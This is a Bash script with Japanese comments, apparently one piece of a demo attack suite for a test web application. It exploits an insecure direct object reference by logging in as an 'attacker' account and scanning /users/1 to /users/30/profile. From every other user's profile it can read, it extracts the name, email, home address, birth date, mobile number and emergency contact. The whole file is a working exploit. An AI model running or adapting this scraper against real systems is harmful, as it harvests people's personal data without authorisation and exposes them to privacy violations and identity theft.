#!/bin/bash
# IDOR: 他ユーザーの個人情報ページを不正閲覧
# /users/{id}/profile は本人のみ閲覧を想定しているが所有者チェックがないため
# ログイン済みなら誰でも他人のIDを指定してアクセスできる。

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== IDOR: 個人情報ページ不正閲覧 ==="
log "攻撃者アカウント: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: 自分のプロフィールページにアクセスして URL 構造とユーザー ID を把握
log "Step1: 自分のプロフィールページから URL 構造を把握..."
USERS_BODY=$(get "/users")
MY_ID=$(echo "$USERS_BODY" | grep -oP "/users/\K\d+(?=/profile|\")" | head -1)
# サイドバーの個人情報リンクからも取得を試みる
if [ -z "$MY_ID" ]; then
    DASH_BODY=$(get "/dashboard")
    MY_ID=$(echo "$DASH_BODY" | grep -oP "/users/\K\d+(?=/profile)" | head -1)
fi
# 一覧ページの自分のリンクから取得
if [ -z "$MY_ID" ]; then
    MY_ID=$(echo "$USERS_BODY" | grep -B2 -A2 "$EMAIL" | grep -oP "/users/\K\d+" | head -1)
fi
[ -z "$MY_ID" ] && MY_ID=1

ok "自分のユーザー ID: $MY_ID"
MY_PROFILE=$(get "/users/$MY_ID/profile")
if echo "$MY_PROFILE" | grep -q "個人情報"; then
    ok "自分のプロフィールページ確認 → /users/$MY_ID/profile"
else
    warn "プロフィールページが見つからない。スキャンは続行する"
fi
sleep_delay

# Step2: ID を連番スキャンして他ユーザーのプロフィールページにアクセス
log "Step2: /users/{id}/profile を連番スキャン (1〜30)..."
FOUND=0
for id in $(seq 1 30); do
    [ "$id" = "$MY_ID" ] && continue

    CODE=$(curl -s -o /dev/null -w "%{http_code}" \
        -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL/users/$id/profile")

    if [ "$CODE" = "200" ]; then
        BODY=$(get "/users/$id/profile")

        # 名前・メールアドレスを抽出
        OWNER_NAME=$(echo "$BODY" | grep -oP '<h2[^>]*>\K[^<]+' | head -1 | xargs)
        OWNER_EMAIL=$(echo "$BODY" | grep -oP '[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}' \
            | grep -v "$EMAIL" | head -1)

        # 個人情報フィールドを抽出
        ADDRESS=$(echo "$BODY" | grep -A1 "住所" | grep -oP '<dd[^>]*>\K[^<]+' | head -1 | xargs)
        BIRTH=$(echo "$BODY"   | grep -A1 "生年月日" | grep -oP '<dd[^>]*>\K[^<]+' | head -1 | xargs)
        MOBILE=$(echo "$BODY"  | grep -A1 "携帯電話" | grep -oP '<dd[^>]*>\K[^<]+' | head -1 | xargs)
        EMERG=$(echo "$BODY"   | grep -A1 "緊急連絡先 氏名" | grep -oP '<dd[^>]*>\K[^<]+' | head -1 | xargs)

        ok "IDOR成功: /users/$id/profile (${OWNER_NAME:-不明} / ${OWNER_EMAIL:-不明})"
        [ -n "$ADDRESS" ] && ok "  住所: $ADDRESS"
        [ -n "$BIRTH"   ] && ok "  生年月日: $BIRTH"
        [ -n "$MOBILE"  ] && ok "  携帯電話: $MOBILE"
        [ -n "$EMERG"   ] && ok "  緊急連絡先: $EMERG"
        FOUND=$((FOUND + 1))
    fi
    sleep 0.2
done

ok "スキャン完了: $FOUND 件の他ユーザー個人情報ページにアクセス成功"
log "IDOR 攻撃完了"
